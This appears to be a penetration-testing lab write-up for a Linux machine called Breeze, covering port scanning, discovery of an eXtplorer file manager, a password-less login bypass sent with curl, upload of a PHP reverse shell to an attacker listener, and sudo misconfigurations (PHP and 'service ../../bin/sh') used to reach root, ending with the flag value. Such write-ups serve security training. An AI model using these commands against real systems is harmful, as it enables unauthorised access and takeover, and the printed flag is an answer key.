BREEZE – Cybersecurity Lab

** Overview **

Breeze is a hands-on Linux penetration testing lab focused on network enumeration, web directory discovery, eXtplorer vulnerability analysis, authentication bypass, PHP reverse shell exploitation, and Linux privilege escalation through misconfigured sudo permissions.

The objective was to identify exposed services, discover the eXtplorer file manager, exploit an authentication bypass vulnerability, obtain unauthorized access to the file management application, upload a PHP reverse shell, establish remote shell access as `www-data`, investigate sudo permissions, escalate privileges to the `harry` user, exploit a service command misconfiguration, and ultimately obtain root access.

** Objectives **

- Identify open ports and running services.
- Perform network enumeration using Nmap.
- Enumerate hidden web directories and files using DIRB.
- Discover the eXtplorer file management application.
- Investigate the eXtplorer authentication bypass vulnerability.
- Identify CVE-2023-54335.
- Bypass authentication using a crafted HTTP POST request.
- Capture and reuse the successful authentication cookie.
- Access the eXtplorer file manager.
- Upload a PHP reverse shell.
- Establish a reverse shell connection.
- Obtain initial access as the `www-data` user.
- Enumerate sudo permissions.
- Identify PHP execution privileges as the `harry` user.
- Perform privilege escalation using PHP.
- Investigate sudo permissions available to `harry`.
- Identify the service command misconfiguration.
- Escalate privileges to root.
- Retrieve the final flag.

** Lab Information **

| Detail | Information |
| ------------------- | -------------------------------- |
| Machine Name | Breeze |
| Hostname | Unfold (as recorded in the report) |
| Target IP | `10.0.0.233` |
| Operating System | Linux |
| Domain | N/A |
| Initial Credentials | `harry` (recorded in the report) |
| Initial Shell User | `www-data` |
| Intermediate User | `harry` |
| Final Access | `root` |
| Web Server | Apache 2.4.56 |
| SSH Version | OpenSSH 8.4p1 Debian 5 |
| Web Application | eXtplorer |
| Main Services | SSH, HTTP |
| Open Ports | 22, 80 |
| Vulnerability | CVE-2023-54335 |

** Tools Used **

Nmap – Network and port scanning
DIRB – Web directory enumeration
Curl – HTTP request testing and authentication bypass
Cookie Manager – Browser cookie modification
PHP – Reverse shell development and command execution
Netcat – Reverse shell listener
Python3 – Interactive TTY shell stabilization
Linux Commands – User and filesystem enumeration
Sudo – Privilege enumeration and escalation analysis

** Methodology **

1. Network Enumeration – Nmap

Performed a network scan against the target machine to identify open ports and running services.

nmap 10.0.0.233

Performed service version detection:

nmap 10.0.0.233 -p- -sC -sV

<img width="1534" height="960" alt="Screenshot 2026-11-20 162135 - Copy" src="https://github.com/user-attachments/assets/06e8ade6-f70b-4a92-9568-adf3e2498b25" />


**Open ports identified:**

| Port | Service |
| ---- | ------- |
| 22 | SSH |
| 80 | HTTP |

**Service information:**

| Service | Version |
| ------- | ------------------------------- |
| SSH | OpenSSH 8.4p1 Debian 5 |
| HTTP | Apache 2.4.56 (Debian) |

The scan confirmed that the target was running Linux with SSH and HTTP services exposed.

2. Web Directory Enumeration – DIRB

Performed web directory enumeration to identify hidden directories and files.

dirb http://10.0.0.233 -w
<img width="1164" height="1142" alt="Screenshot 2026-11-20 162527 - Copy" src="https://github.com/user-attachments/assets/11295d8f-12b1-4217-b818-2c803381183d" />


DIRB used its default `common.txt` wordlist to discover accessible directories and files.

**Important finding:**

/filemanager

The `/filemanager` directory was identified as an interesting target for further investigation.

3. eXtplorer Web Application Discovery

Accessed the discovered directory through the browser:

http://10.0.0.233/filemanager
<img width="2550" height="1058" alt="Screenshot 2026-11-20 162228 - Copy" src="https://github.com/user-attachments/assets/fb787721-42c1-48f8-a15a-ab5eeda7b54a" />

The webpage displayed an eXtplorer login interface.

eXtplorer is a web-based file management application that allows users to manage files and directories through a browser.

Further investigation focused on identifying potential authentication vulnerabilities in the application.

4. Vulnerability Identification – CVE-2023-54335

Through vulnerability research, identified a security vulnerability affecting eXtplorer.

**Identified vulnerability:**

CVE-2023-54335
<img width="1428" height="826" alt="Screenshot 2026-11-20 162305 - Copy" src="https://github.com/user-attachments/assets/29c4b83f-ca76-4a17-a875-253f68e324f7" />


According to the lab report, the vulnerability allows authentication bypass through specially crafted login requests.

The vulnerability was investigated to determine whether authentication could be bypassed without providing a valid password.

5. Authentication Bypass – HTTP POST Request

Tested the eXtplorer login functionality by sending a crafted HTTP POST request to the application's login endpoint.

The request was sent without providing a password.

The application returned a successful authentication response.

**Important response:**


{
  "action": "login",
  "message": "Login successful!",
  "error": "Login successful!",
  "success": true
}

The response also contained a session cookie in the HTTP `Set-Cookie` header.

This confirmed that the authentication bypass was successful.

6. Session Cookie Extraction

Captured the successful authentication cookie using Curl.

The response was saved into a local cookie file:


curl -i -c cookies.txt \
-X POST http://10.0.0.233/filemanager/index.php \
-H "X-Requested-With: XMLHttpRequest" \
-d "option=com_extplorer" \
-d "action=login" \
-d "type=extplorer" \
-d "username=admin" \
-d "lang=english"
<img width="1366" height="670" alt="Screenshot 2026-11-20 162557 - Copy" src="https://github.com/user-attachments/assets/dca0b2bd-fa10-4401-a2b6-d1e647a0d32e" />

**Discovered session cookie:**


lcttcn29sie4c4frkvtl9q9102
<img width="1380" height="454" alt="Screenshot 2026-11-20 162618 - Copy" src="https://github.com/user-attachments/assets/afab7dbe-f645-4337-8f84-3ac50a039bad" />


The successful session cookie was required to access the protected file management interface.

7. Cookie Manipulation – Cookie Manager

Opened the browser's Cookie Manager extension to modify the existing session cookie.

The process involved:

1. Accessing the eXtplorer login page.
2. Opening the Cookie Manager extension.
3. Locating the existing eXtplorer cookie.
4. Replacing its value with the successfully obtained authentication cookie.
5. Saving the modified cookie.
6. Reloading the webpage.
<img width="2560" height="1268" alt="Screenshot 2026-11-20 162405 - Copy" src="https://github.com/user-attachments/assets/b01c8b9d-07d4-48dd-820d-4ac2bc7cc431" />
<img width="2560" height="1122" alt="Screenshot 2026-11-20 162635 - Copy" src="https://github.com/user-attachments/assets/8b58c1a4-d937-421d-bec0-921a7057797c" />



After updating the session cookie, the browser successfully accessed the eXtplorer home page.

**Finding:**

Successfully bypassed the login interface and obtained access to the eXtplorer file manager.
<img width="2560" height="1336" alt="Screenshot 2026-11-20 162657 - Copy" src="https://github.com/user-attachments/assets/8e4ff981-d6d9-4638-84db-adf081b060a8" />


8. PHP Reverse Shell Preparation

After obtaining access to the eXtplorer file manager, the next objective was to establish remote shell access.

Prepared a PHP reverse shell file.

The PHP reverse shell was configured with the attacker's IP address and the desired listening port.

**Listener configuration recorded in the report:**


Attacker IP: 10.0.0.68
Listening Port: 1234
<img width="2560" height="1348" alt="Screenshot 2026-11-20 162847 - Copy" src="https://github.com/user-attachments/assets/e6ce852c-1965-4e6f-b813-22d788789344" />


The reverse shell was prepared to connect back to the attacker's machine.

9. PHP Reverse Shell Upload

Used the eXtplorer file manager's upload functionality to upload the prepared PHP reverse shell.
<img width="2560" height="1360" alt="Screenshot 2026-11-20 163023 - Copy" src="https://github.com/user-attachments/assets/ff20884d-268d-416d-a7fe-fc86633852e3" />


The uploaded file was saved successfully.

After uploading the file, accessed it through the browser using its corresponding URL.
<img width="2560" height="1336" alt="Screenshot 2026-11-20 163135 - Copy" src="https://github.com/user-attachments/assets/9ded6e39-0e95-43cb-a2e6-7d5cae77895f" />


The PHP script executed on the target server and initiated a reverse connection to the attacker's machine.

10. Initial Shell Access – Netcat

Started a Netcat listener on the attacker's machine:

nc -lvnp 1234
<img width="1384" height="524" alt="Screenshot 2026-11-20 163147 - Copy" src="https://github.com/user-attachments/assets/ea426ff0-0257-49ca-b704-c7b7343a3edc" />


After accessing the uploaded PHP reverse shell through the browser, a reverse connection was successfully established.

**Initial compromised user:**

www-data

The connection confirmed successful remote code execution through the vulnerable eXtplorer application.

The target was running a Linux system with a reverse shell under the Apache web server account.

11. Interactive TTY Shell Stabilization

The initial reverse shell did not provide a fully interactive terminal.

Used Python3 to spawn a more interactive Bash shell.

python3 -c 'import pty; pty.spawn("/bin/bash")'


This improved shell interaction and made further privilege enumeration easier.

12. Linux Privilege Enumeration – sudo -l

Investigated the sudo permissions available to the compromised `www-data` user.

Executed:

sudo -l

<img width="1398" height="368" alt="Screenshot 2026-11-20 163432 - Copy" src="https://github.com/user-attachments/assets/7c47b1a5-e5c4-4f91-91a7-c47421dfe21e" />


**Finding:**

The `www-data` user was permitted to execute the following command as the `harry` user without requiring a password:

(harry) NOPASSWD: /usr/bin/php

This indicated a potentially dangerous sudo misconfiguration because PHP can execute system commands.

The permission provided an opportunity to escalate privileges from `www-data` to `harry`.

13. Privilege Escalation – www-data to harry

Used the permitted PHP executable to execute a shell command under the `harry` account.

Executed:

sudo -u harry /usr/bin/php -r 'system("/bin/sh -i");'

<img width="1260" height="314" alt="Screenshot 2026-11-20 163705 - Copy" src="https://github.com/user-attachments/assets/1ce2011c-e98b-442d-9e09-d714f08f3d95" />


The command successfully launched a shell with the privileges of the `harry` user.

Verified the current user:

whoami

**Output:**

harry

Successfully escalated access from `www-data` to `harry`.

14. Privilege Enumeration – harry User

Investigated the sudo permissions available to the `harry` user.

Executed:

sudo -l
<img width="1532" height="163" alt="WhatsApp Image 2026-11-23 at 4 30 48 PM" src="https://github.com/user-attachments/assets/d351b1d0-db1d-494b-90df-46fa0f3d1aba" />


**Finding:**

The `harry` user was permitted to execute the following service command without requiring a password:

(ALL) NOPASSWD: /usr/sbin/service

The unrestricted use of the service command presented another privilege escalation opportunity.

Further investigation focused on the service executable and its ability to invoke other commands.

15. Privilege Escalation – Service Command

Investigated the service executable:

ls -l /usr/sbin/service

The report identified the service command as an executable owned by root.

The sudo configuration allowed the `harry` user to execute this command with root privileges.

Used the following command to obtain a root shell:

sudo service ../../bin/sh
<img width="1205" height="396" alt="Screenshot 2026-12-14 124627" src="https://github.com/user-attachments/assets/fd98a897-9a21-49ae-b437-5d246e566052" />

The command successfully launched a shell with root privileges.

16. Root Access Verification

Verified the current user identity:

whoami

**Output:**

root

Successfully obtained root access to the target machine.

The privilege escalation chain was completed through two separate sudo misconfigurations:

- `www-data` to `harry` using PHP.
- `harry` to `root` using the service command.

17. Final Flag Discovery

After obtaining root access, navigated to the root user's home directory.

cd /root
ls

Identified the final flag file:

flag.txt

Read the file:

cat flag.txt
<img width="652" height="266" alt="Screenshot 2026-11-20 164113 - Copy" src="https://github.com/user-attachments/assets/3b324c0e-2dc7-482b-aa13-24dfd9257835" />

**Final Flag:**

6d3801a26ae95cae9973b8f1c0a3eb44

Successfully retrieved the final flag and completed the Breeze lab.

** Key Skills Demonstrated **

- Network Enumeration
- Nmap Port Scanning
- Service Version Detection
- Web Directory Enumeration
- DIRB
- Web Application Security
- eXtplorer Security Analysis
- CVE Research
- Authentication Bypass
- HTTP POST Request Analysis
- Curl
- Session Cookie Extraction
- Cookie Manipulation
- PHP Reverse Shell
- File Upload Vulnerability Analysis
- Netcat
- Reverse Shell Management
- Python TTY Shell Stabilization
- Linux User Enumeration
- Sudo Permission Analysis
- PHP Command Execution
- Linux Privilege Escalation
- Service Command Misconfiguration
- Root Access Verification
- Post-Exploitation
- Security Documentation
